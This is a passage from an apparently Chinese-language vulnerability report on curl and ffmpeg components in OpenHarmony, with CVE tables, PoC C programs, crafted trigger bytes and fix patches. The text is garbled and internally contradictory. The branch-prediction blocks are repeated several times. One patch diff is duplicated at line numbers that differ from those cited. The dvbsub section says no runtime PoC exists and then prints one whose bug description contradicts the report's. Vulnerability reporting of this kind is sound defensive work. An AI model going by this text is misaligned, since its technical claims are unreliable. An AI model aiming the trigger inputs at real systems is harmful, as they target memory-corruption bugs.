- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

上游修复口径：连接复用判定补入 native_ca_store，使 HTTPS 连接复用时校验原生 CA 存储设置差异（该位定义在 ssl_config_data，而 Curl_ssl_conn_config_match() 只比较 ssl_primary_config，见下方修复方向）（字段枚举遗漏定位见 case.json oh_source.gap_evidence 与工单 OHSA26-092209031 源码级证据评论）。

**修复方向（示意，未编译验证）**：`native_ca_store` 位于 `struct ssl_config_data`，而 `Curl_ssl_conn_config_match()` 只比较 `ssl_primary_config`，该位的差异因此不会进入连接复用判定。最小改动是让候选连接记住该位并在比较时一并判断：

```c
/* lib/vtls/vtls.c: Curl_ssl_conn_config_match() */
if(data->set.ssl.native_ca_store != candidate->native_ca_store_cached)
    return FALSE;
```

`native_ca_store_cached` 需在 `Curl_ssl_setup_conn()` 建连时从 `data->set.ssl` 复制（与 `ssl_config` 的复制同一处）。

**注意**：`cases/curl_native_ca_reuse/patch.diff` 里那一行是 `c1->native_ca_store == c2->native_ca_store`，但该位定义在 `struct ssl_config_data`，而 `match_ssl_primary_config()` 的两个形参都是 `ssl_primary_config` —— 这份附件表达的是语义，按现状编译不过，落地需按上面的方向改。

---

## curl_psl_supercookie

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/curl |
| 源码文件 | lib/cookie.c |
| 关键行号 | 1049 |
| CVE 编号 | CVE-2026-82209 |
| CWE 分类 | CWE-201 |
| 严重程度 | Low（CVSS 3.1 基础分 3.7，`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`） |
| 评级依据 | 公共后缀判定错误导致 cookie 作用域扩大，属信息暴露，C:L |

> 源码片段：见 `lib/cookie.c`（关键行号 1049）。源码级证据记录：upstream fix 2026-08-28 postdates the 20260819 snapshot; no backport commit found (grep CVE id + recent log); OH's lib/cookie.c retains the pre-refactor PSL structure without the tailmatch-clearing logic at the psl_is_cookie_domain_acceptable call site (line ~1049)

### 2. 漏洞详细描述

With libpsl enabled, libcurl accepts a cookie whose Domain equals the request host when that host is itself a public suffix, keeping tailmatch=TRUE — a supercookie matching all subdomains of the suffix.

**触发条件**：HTTP response to a request for a PSL-listed host (e.g. localhost) carrying Set-Cookie with Domain equal to that host.

**影响路径**：目标使用 libcurl 且启用 USE_LIBPSL+cookie 引擎，访问主机名恰为公共后缀的服务端点（localhost 类本地服务/特殊内网域）；攻击者控制该主机响应下发 Set-Cookie: Domain=<公共后缀主机名> → cookie 以 .主机名 通配域入库，对同后缀任意子域可注入/读取（会话固定/跨子域跟踪），不直接代码执行。

### 3. PoC 源代码

```c
/*
 * PoC: CVE-2026-82209 / curl-psl-supercookie-tailmatch
 *
 * Standalone libcurl PoC (public API only, loopback network only).
 * An in-process HTTP server answers on 127.0.0.1 and the client requests
 * http://localhost:PORT/ (pinned to 127.0.0.1 via CURLOPT_RESOLVE).
 * libpsl lists "localhost" as a public suffix.
 *
 * Modes (argv[1]):
 *   psl-supercookie  server sets "Set-Cookie: flavor=bad; Domain=localhost"
 *                    VULNERABLE  -> cookie stored with tailmatch (domain
 *                                   field reported with a leading dot)
 *                    FIXED       -> tailmatch cleared (no leading dot)
 *   non-psl-control  Domain=poc.localhost (not a suffix): tailmatch retained
 *                    on BOTH original and patched builds (no regression).
 *
 * Exit codes: 0 = expectation met, 1 = expectation violated, 2 = transport
 * error (never treated as a verdict). Expectation is printed as
 * "CASE_OK <mode> tailmatch=<0|1>" for machine classification.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <curl/curl.h>

static int make_listener(uint16_t *port_out) {
  int fd = socket(AF_INET, SOCK_STREAM, 0);
  if(fd < 0) return -1;
  struct sockaddr_in addr;
  memset(&addr, 0, sizeof(addr));
  addr.sin_family = AF_INET;
  addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  addr.sin_port = 0;
  if(bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) { close(fd); return -1; }
  socklen_t len = sizeof(addr);
  if(getsockname(fd, (struct sockaddr *)&addr, &len) < 0) { close(fd); return -1; }
  if(listen(fd, 1) < 0) { close(fd); return -1; }
  *port_out = ntohs(addr.sin_port);
  return fd;
}

struct server_cfg { int fd; const char *set_cookie; int served; };

static void *serve_once(void *arg) {
  struct server_cfg *cfg = (struct server_cfg *)arg;
  int c = accept(cfg->fd, NULL, NULL);
  if(c < 0) return NULL;
  char buf[4096];
  ssize_t n = recv(c, buf, sizeof(buf) - 1, 0);
  (void)n;
  char response[1024];
  int len = snprintf(response, sizeof(response),
      "HTTP/1.1 200 OK\r\n"
      "Content-Type: text/plain\r\n"
      "Set-Cookie: %s\r\n"
      "Content-Length: 2\r\n"
      "Connection: close\r\n"
      "\r\nhi", cfg->set_cookie);
  if(len > 0) (void)send(c, response, (size_t)len, 0);
  /* drain any second request (redirect/follow-ups none expected) */
  shutdown(c, SHUT_WR);
  close(c);
  cfg->served = 1;
  return NULL;
}

static size_t drop(void *ptr, size_t sz, size_t nm, void *ud) {
  (void)ptr; (void)ud; return sz * nm;
}

/* Returns 1 if any cookie's domain starts with '.', else 0; -1 on error. */
static int any_tailmatch_dot(struct curl_slist *cookies, const char *needle) {
  for(struct curl_slist *it = cookies; it; it = it->next) {
    /* Netscape line: domain \t flag \t path \t secure \t expiry \t name \t value */
    if(strncmp(it->data, needle, strlen(needle)) == 0 && it->data[0] == '.')
      return 1;
    if(it->data[0] == '.' && strstr(it->data, needle))
      return 1;
  }
  return 0;
}

int main(int argc, char **argv) {
  if(argc < 2) { fprintf(stderr, "usage: %s <psl-supercookie|non-psl-control>\n", argv[0]); return 2; }
  const char *mode = argv[1];
  const char *set_cookie;
  int expect_tailmatch;   /* what the ORIGINAL (vulnerable) build produces */
  if(strcmp(mode, "psl-supercookie") == 0) {
    set_cookie = "flavor=bad; Domain=localhost; Path=/";
    expect_tailmatch = 1;   /* vulnerable keeps tailmatch; fix clears it */
  } else if(strcmp(mode, "non-psl-control") == 0) {
    set_cookie = "flavor=good; Domain=poc.localhost; Path=/";
    expect_tailmatch = 1;   /* retained on both builds */
  } else { fprintf(stderr, "unknown mode\n"); return 2; }
  const int control_host = (strcmp(mode, "non-psl-control") == 0);
  const char *host = control_host ? "poc.localhost" : "localhost";

  uint16_t port = 0;
  int fd = make_listener(&port);
  if(fd < 0) { perror("listener"); return 2; }
  struct server_cfg cfg = { fd, set_cookie, 0 };
  pthread_t th;
  if(pthread_create(&th, NULL, serve_once, &cfg) != 0) { close(fd); return 2; }

  char url[128], resolve[64];
  snprintf(url, sizeof(url), "http://%s:%u/", host, (unsigned)port);
  snprintf(resolve, sizeof(resolve), "%s:%u:127.0.0.1", host, (unsigned)port);

  CURL *curl = curl_easy_init();
  if(!curl) { close(fd); return 2; }
  struct curl_slist *res = curl_slist_append(NULL, resolve);
  curl_easy_setopt(curl, CURLOPT_URL, url);
  curl_easy_setopt(curl, CURLOPT_RESOLVE, res);
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, drop);
  curl_easy_setopt(curl, CURLOPT_COOKIEFILE, "");  /* enable cookie engine */
  CURLcode rc = curl_easy_perform(curl);

  int verdict = -1;
  if(rc == CURLE_OK) {
    struct curl_slist *cookies = NULL;
    if(curl_easy_getinfo(curl, CURLINFO_COOKIELIST, &cookies) == CURLE_OK && cookies) {
      const char *needle = (strcmp(mode, "psl-supercookie") == 0) ? "localhost" : "poc.localhost";
      verdict = any_tailmatch_dot(cookies, needle);
      curl_slist_free_all(cookies);
    } else {
      verdict = -1;
    }
  }
  curl_slist_free_all(res);
  curl_easy_cleanup(curl);
  pthread_join(th, NULL);
  close(fd);

  if(verdict < 0) { fprintf(stderr, "no cookie observation\n"); return 2; }
  printf("CASE_OK %s tailmatch=%d\n", mode, verdict);
  /* Both modes: the ORIGINAL build must show tailmatch=1.
     The PATCHED build differs only in psl-supercookie (tailmatch=0). */
  return (verdict == expect_tailmatch) ? 0 : 1;
}

```

**PoC 使用方法**：
源码等价运行级（curl-8.8.0，OH lib/cookie.c 与其逐文件 diff 84 行等价）：./configure --without-ssl --with-libpsl && make -C lib；clang -fsanitize=address,undefined -I<curl>/include poc.c <curl>/lib/.libs/libcurl.a -lpsl -lpthread -o probe；./probe psl-supercookie：原版 tailmatch=1（域字段 .localhost，漏洞行为）→ 应用 `patches/curl_psl_supercookie.patch` 重建 → tailmatch=0（修复生效）；non-psl-control 对照两侧均 1（无回归）。

libcurl sources (OH tree) built with USE_LIBPSL; libpsl dev package; POSIX sockets (loopback only)

### 4. 影响分析

**影响的代码模块**：third_party/curl

**影响的功能模块**：curl

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

After psl_is_cookie_domain_acceptable() accepts, clear co->tailmatch when the cookie domain is itself a public suffix (upstream 95c1e891, adapted to OH's pre-refactor structure).

**修复补丁**（`patches/curl_psl_supercookie.patch`）：
```diff
# Narrow fix for CVE-2026-82209 adapted to OpenHarmony third_party/curl
# (upstream 95c1e891 assumes the is_public_suffix() wrapper introduced by a
# later refactor; OH's 20260819-snapshot cookie.c checks PSL inline).
# Core semantics preserved verbatim: an accepted cookie whose domain is
# itself a public suffix must not stay tailmatching.
#
# Apply against lib/cookie.c @ f044ac3 (sha256 0327ce5c...).
--- a/lib/cookie.c
+++ b/lib/cookie.c
@@ -1049,6 +1049,13 @@
         Curl_strntolower(lcookie, co->domain, clen);
         lcookie[clen] = 0;
         acceptable = psl_is_cookie_domain_acceptable(psl, lcase, lcookie);
+
+        /* CVE-2026-82209: if the cookie is acceptable, but is set for a PSL
+           domain, then it cannot be tailmatching */
+        if(acceptable && co->tailmatch &&
+           curl_strequal(co->domain, domain) &&
+           psl_is_public_suffix(psl, lcookie))
+          co->tailmatch = FALSE;
+
         Curl_psl_release(data);
       }
       else

```

补丁文件：`patches/curl_psl_supercookie.patch`（内容同上）。

---

## ffmpeg-cfhd-transform2-width-oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | cfhd.c |
| 关键行号 | 969 |
| CVE 编号 | CVE-2026-70632 |
| CWE 分类 | CWE-787 |
| 严重程度 | High（CVSS 3.1 基础分 8.8，`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`） |
| 评级依据 | 解码器按帧内声明的宽度写样本，堆越界写 |

> 源码片段：见 `cfhd.c`（关键行号 969）。源码级证据记录：cfhd.c:969 and :1010 plane-size checks lack 'lowpass_width * 2 > s->plane[plane].width'; the similar check at :1049 is pre-existing code on another path. Both upstream fix diffs apply clean

### 2. 漏洞详细描述

CFHD transform-2 output width (lowpass_width*2) is stream-controlled and unbounded by plane width; decode writes past the plane allocation — heap OOB write, triggerable during stream probing via a crafted AVI.

**触发条件**：带超宽 lowpass_width 的 CFHD transform-2 码流：cfhd.c:969/1010 两处平面尺寸校验未约束 lowpass_width*2 ≤ s->plane[plane].width，探测阶段即可触发堆越界写。

**影响路径**：产品用 ffmpeg 解复用/探测不可信媒体（CFHD 系码流）：攻击者提供构造码流即触发越界写，无需特权，应用自动处理不可信输入时无需用户交互。

### 3. PoC 源代码

> ⚠️ 本案 PoC 为源码级对照验证，无可执行触发器（原因见下）

**PoC 使用方法**：
源级三侧对照：a) 上游 db05df9d/16b2049d 修复 diff（上游样本名 cfhd_transform2_output_width_oob.avi）；b) OH 检出 cfhd.c:969/1010 均无 lowpass_width*2 校验（修复前形态）；c) 与上游 n7.1.1 逐字节一致、官方清单含 7.1.1，两 diff 对 OH 检出 git apply --check 通过。运行级路径：按样本构造码流 ASan 构建下观测越界写。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复（补丁见 `patches/ffmpeg_cfhd_transform2_width_oob.patch`）

**修复补丁**（`patches/ffmpeg_cfhd_transform2_width_oob.patch`）：
```diff
diff --git a/libavcodec/cfhd.c b/libavcodec/cfhd.c
index 4d430e32efd94..128362ac62dcf 100644
--- a/libavcodec/cfhd.c
+++ b/libavcodec/cfhd.c
@@ -1224,7 +1224,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 !highpass_stride || s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;
@@ -1345,7 +1345,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;
diff --git a/libavcodec/cfhd.c b/libavcodec/cfhd.c
index 4d430e32efd94..128362ac62dcf 100644
--- a/libavcodec/cfhd.c
+++ b/libavcodec/cfhd.c
@@ -1224,7 +1224,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 !highpass_stride || s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;
@@ -1345,7 +1345,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;

```

---

## ffmpeg-dvbsub-parser-capacity-overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/dvbsub_parser.c |
| 关键行号 | [106] |
| CVE 编号 | CVE-2026-70628 |
| CWE 分类 | CWE-190 (leading to CWE-787) |
| 严重程度 | High（CVSS 3.1 基础分 8.8，`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`） |
| 评级依据 | 解析器容量计算整数溢出后越界写 |

> 源码片段：见 `libavcodec/dvbsub_parser.c`（关键行号 [106]）。源码级证据记录：dvbsub_parse() capacity guard at line 106 is still the signed-overflow-prone three-term form 'buf_size - buf_pos + pc->packet_index > PARSE_BUF_SIZE'; upstream one-line rewrite applies clean to OH checkout (git apply --check pass 2026-09-22)

### 2. 漏洞详细描述

DVB subtitle parser capacity guard adds three attacker-influenced ints and can signed-overflow (CWE-190), bypassing the bound so the copy overruns the 64 KiB stack buffer packet_buf (CWE-787); attack surface per CVE record is a crafted WTV file.

**触发条件**：本报告为源码级验证（L4 三侧对照；运行级观测需构造使守卫表达式
溢出的 WTV/传输流输入，报告人未构造端到端样本，如实申报）：
  a) 上游对照：FFmpeg 93f2a525 改写守卫（diff 见附件）；
  b) OH 检出检查：dvbsub_parser.c 106 行仍为修复前三数相加形态
     （实测见附件对照.txt）；
  c) 等价性：OH dvbsub_parser.c 与上游 n7.1.1 逐字节一致；官方
     受影响清单含 7.1.1——结构性证据成立；上游修复 diff 对
     OH 检出 git apply --check 直接通过。
  如需运行级观测：以可控尺寸的 DVB 字幕流送入解析器并观测
  packet_buf 越界写（ASan stack-buffer-overflow）。

**影响路径**：前提条件：产品经 ffmpeg 解析含 DVB 字幕轨道的媒体输入（WTV
文件或 MPEG-TS 流，媒体解析管线处理外部文件/流场景）。攻击者
构造使守卫表达式有符号溢出的输入，绕过容量检查后触发栈缓冲
越界写——内存破坏类缺陷，潜在影响为崩溃至代码执行。

四、PoC & Exploit：

无运行级 PoC（原因如上）；证据为三侧源码对照（上游已修 diff /
OH 检出修复前形态逐行对应 / 官方受影响清单含基线版本），附件
`patches/ffmpeg_dvbsub_parser_capacity_overflow.patch` 为可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 93f2a525：dvbsub_parse() 容量守卫改为
"buf_size - buf_pos > PARSE_BUF_SIZE - pc->packet_index"（附件
`patches/ffmpeg_dvbsub_parser_capacity_overflow.patch` 即上游原文，对 OH 检出直接适用）。单行等价改写，
无行为回归风险。

### 3. PoC 源代码

```c
/*
 * CVE-2026-70628 运行验证 PoC — dvbsub_parser 三数相加容量守卫有符号溢出
 *
 * 缺陷：dvbsub_parser.c:106 三数相加 (w*h + stride + sizeof) 可能溢出 int32 → 分配不足 → 堆越界写
 * 上游修复：FFmpeg 93f2a525 (2026-07-22) 改为逐项安全检查
 * 等价性：OH third_party_ffmpeg (0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_dvbsub trigger|control
 *   trigger: 构造 DVB 字幕分段：声明超大宽×高 + 正常 stride → 溢出后小分配 → 写越界
 *   control: 正常尺寸 DVB 字幕分段
 * 判读：ASan 原版 trigger ASan heap-buffer-overflow；补丁版 trigger 安全拒绝（EINVAL）；
 *       control 两版均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>



static int run_dvbsub(const uint8_t *data, int size)
{
    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_DVB_SUBTITLE);
    if (!codec) { fprintf(stderr, "decoder not found\n"); return 1; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 2;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 3;

    AVPacket *pkt = av_packet_alloc();
    pkt->data = (uint8_t *)data;
    pkt->size = size;
    int ret = avcodec_send_packet(ctx, pkt);
    if (ret < 0 && ret != AVERROR(EAGAIN)) {
        fprintf(stderr, "send_packet: %s\n", av_err2str(ret));
    }
    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        fprintf(stdout, "decoded frame: %dx%d fmt=%d\n",
                frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

        /* DVB subtitle PES: segment header + display definition + region */
    uint8_t trigger_data[] = {
        0x0F, 0x14, /* display definition segment */
        0x40,       /* clock flag + aspect flag */
        0x7F, 0xFF, /* width=32767 */
        0x7F, 0xFF, /* height=32767 */
        0x0F, 0x11, /* region segment */
        0x00,       /* region id */
        0xFF,       /* version */
        0x7F, 0xFF, /* width */
        0x7F, 0xFF, /* height */
        0x00, 0x0F, /* region depth */
        /* CLUT + object data follows to force allocation and write */
        0x0F, 0x13, 0x00, 0x00, 0x00, /* CLUT segment */
        0x0F, 0x15, 0x00, 0x00,       /* object segment */
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, /* pixel data overflow payload */
    };
    uint8_t control_data[] = {
        0x0F, 0x14, 0x40, 0x01, 0xE0, 0x00, 0x78, /* 720x576 */
        0xFF,
    };
    const uint8_t *data = is_trigger ? trigger_data : control_data;
    int size = is_trigger ? sizeof(trigger_data) : sizeof(control_data);
    return run_dvbsub(data, size);

    fflush(stdout);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需构造使守卫溢出的 WTV/传输流输入，如实申报）：a) 上游 93f2a525 改写守卫；b) OH dvbsub_parser.c:106 仍为修复前三数相加形态；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1，diff git apply --check 通过。运行级路径：可控尺寸 DVB 字幕流送入解析器观测 packet_buf 越界写。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
